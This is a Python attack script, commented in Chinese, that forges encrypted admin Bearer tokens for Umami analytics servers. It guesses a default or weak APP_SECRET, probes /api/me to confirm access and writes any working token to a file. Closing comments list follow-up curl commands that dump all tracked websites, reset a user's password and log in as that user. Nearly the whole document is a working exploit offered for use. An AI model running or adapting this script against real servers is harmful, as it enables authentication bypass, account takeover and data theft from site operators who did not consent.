#!/usr/bin/env python3
# Umami 默认 APP_SECRET -> 离线伪造加密 Bearer 会话
# 依赖: pip install requests cryptography
# 用法: python umami_forge_bearer.py <base_url> <userId> [secret_candidate ...]
import hashlib, hmac, base64, os, sys, json
import requests, urllib3
urllib3.disable_warnings()

SECRET_DEFAULT = "replace-me-with-a-random-string"

def secret(x): return hashlib.sha512(x.encode()).hexdigest()
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=')
def b64u_s(s): return b64u(s.encode() if isinstance(s, str) else s)

def sign_hs256(payload, key):
    h = b64u_s(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(',', ':')))
    p = b64u_s(json.dumps(payload, separators=(',', ':')))
    sig = hmac.new(key.encode(), h + b'.' + p, hashlib.sha256).digest()
    return b'.'.join([h, p, b64u(sig)]).decode()

def encrypt(value, password):
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    salt = os.urandom(64)          # 64B salt
    iv = os.urandom(16)            # 16B iv
    key = hashlib.pbkdf2_hmac('sha512', password.encode(), salt, 10000, 32)
    tag_and_ct = AESGCM(key).encrypt(iv, str(value).encode(), None)   # ct||tag
    ct, tag = tag_and_ct[:-16], tag_and_ct[-16:]
    return base64.b64encode(salt + iv + tag + ct).decode()            # base64(salt|iv|tag|ct)

def forge(uid, sec_input):
    s = secret(sec_input)
    return encrypt(sign_hs256({"userId": uid, "role": "admin"}, s), s)

def main():
    base = sys.argv[1].rstrip('/')
    uid = sys.argv[2]
    cands = sys.argv[3:] or [
        SECRET_DEFAULT,
        "postgresql://umami:umami@db:5432/umami",
        "postgresql://umami:umami@localhost:5432/umami",
        "postgresql://postgres:postgres@db:5432/umami",
        "umami", "changeme", "ChangeMe123", "secret",
    ]
    # 0) 基线：应当 401
    r = requests.get(base + "/api/me", timeout=12, verify=False)
    print("[baseline] /api/me no-auth ->", r.status_code, r.text[:80].replace('\n', ' '))
    for c in cands:
        tok = forge(uid, c)
        try:
            r = requests.get(base + "/api/me", timeout=12, verify=False,
                             headers={"Authorization": "Bearer " + tok})
        except Exception as e:
            print(repr(c), "ERR", e); continue
        print(repr(c), r.status_code, r.text[:160].replace('\n', ' '))
        if r.status_code == 200 and '"user":null' not in r.text:
            print(">>> HIT candidate:", repr(c))
            print(">>> token:", tok)
            open("FORGED_token.txt", "w").write(tok)
            return
    print("no candidate hit; APP_SECRET likely customized")

if __name__ == "__main__":
    main()

# ---- 后续动作（命中后）----
# curl -s -H "Authorization: Bearer $TOK" "<base>/api/websites?pageSize=1000"
# curl -s -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
#      -d '{"password":"NewPass!2026"}' "<base>/api/users/<userId>"
# curl -s -X POST -H 'Content-Type: application/json' \
#      -d '{"username":"<user>","password":"NewPass!2026"}' "<base>/api/auth/login"